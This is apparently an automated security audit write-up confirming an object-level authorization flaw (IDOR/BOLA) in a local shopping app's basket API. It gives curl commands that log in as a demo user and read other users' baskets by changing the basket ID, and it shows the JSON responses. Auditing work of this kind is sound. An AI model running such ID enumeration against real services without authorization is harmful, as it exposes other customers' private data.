# H10 Audit — Independent reproduction (basketAccessChallenge)

**Hypothesis**: IDOR/BOLA on basket API allows viewing another user's shopping basket by ID (e.g. `GET /rest/basket/{id}`).  
**Class**: `basketAccessChallenge`  
**Endpoint**: `GET /rest/basket/{id}`  
**Auditor method**: independent-subagent (own login, own markers, no verifier evidence consulted)  
**Target**: `http://localhost:3000`  
**Date**: 2026-08-02

## Success criterion (auditor-defined)

Authenticated as user A (known basket id `bid_A`), a `GET /rest/basket/{bid_B}` where `bid_B != bid_A` returns HTTP 200 with basket JSON whose `data.UserId` is not user A's id (or products belonging to another account). That demonstrates missing object-level authorization.

## Steps performed

### 1. Baseline: unauthenticated access is denied

```bash
curl -s -o /dev/null -w "%{http_code}" http://localhost:3000/rest/basket/1
```

**Result**: `401 Unauthorized` — endpoint requires a JWT; not an open unauthenticated leak.

### 2. Authenticate as `demo` (independent session)

```bash
curl -s -X POST http://localhost:3000/rest/user/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"demo","password":"demo"}'
```

**Result** (abridged):

```json
{
  "authentication": {
    "token": "<JWT>",
    "bid": 8,
    "umail": "demo"
  }
}
```

So the demo account's legitimate basket is **id 8**, user id 17 (from JWT payload / own-basket response).

### 3. Own basket (control)

```bash
curl -s "http://localhost:3000/rest/basket/8" \
  -H "Authorization: Bearer <JWT>"
```

**Result**: HTTP 200

```json
{
  "status": "success",
  "data": {
    "id": 8,
    "coupon": null,
    "UserId": 17,
    "Products": []
  }
}
```

### 4. Foreign basket (attack)

Same JWT, different basket id:

```bash
curl -s "http://localhost:3000/rest/basket/1" \
  -H "Authorization: Bearer <JWT>"
```

**Result**: HTTP **200** with full basket of another user:

```json
{
  "status": "success",
  "data": {
    "id": 1,
    "coupon": null,
    "UserId": 1,
    "createdAt": "2026-08-02T17:42:02.931Z",
    "updatedAt": "2026-08-02T17:42:02.931Z",
    "Products": [
      {
        "id": 1,
        "name": "Apple Juice (1000ml)",
        "price": 1.99,
        "BasketItem": { "ProductId": 1, "BasketId": 1, "quantity": 2 }
      },
      {
        "id": 2,
        "name": "Orange Juice (1000ml)",
        "price": 2.99,
        "BasketItem": { "ProductId": 2, "BasketId": 1, "quantity": 3 }
      },
      {
        "id": 3,
        "name": "Eggfruit Juice (500ml)",
        "price": 8.99,
        "BasketItem": { "ProductId": 3, "BasketId": 1, "quantity": 1 }
      }
    ]
  }
}
```

Also confirmed HTTP 200 for baskets **2** (`UserId: 2`) and **3** (`UserId: 3`) with the same demo token.

## Comparison that proves IDOR

| Request | Auth | Basket id | Response | Owner (`UserId`) |
|---------|------|-----------|----------|------------------|
| GET /rest/basket/1 | none | 1 | 401 | n/a |
| GET /rest/basket/8 | demo JWT | 8 (own) | 200 | 17 (demo) |
| GET /rest/basket/1 | demo JWT | 1 (foreign) | **200** | **1** (other user) |
| GET /rest/basket/2 | demo JWT | 2 (foreign) | **200** | **2** |
| GET /rest/basket/3 | demo JWT | 3 (foreign) | **200** | **3** |

Authenticated user with `bid=8` / `UserId=17` retrieved basket content owned by `UserId=1` (and others) without any ownership check failing the request.

## Independent source note (supporting, not sole basis)

Live HTTP alone is sufficient. For completeness, `routes/basket.ts` `retrieveBasket()` loads by `id` only and returns the row; it does not compare `basket.UserId` to the authenticated user (it only uses the mismatch for challenge scoring). That matches the live behavior.

## Verdict

**audited-confirmed** — independently reproduced: any authenticated customer can enumerate `GET /rest/basket/{id}` and read other users' baskets and line items (classic BOLA/IDOR).
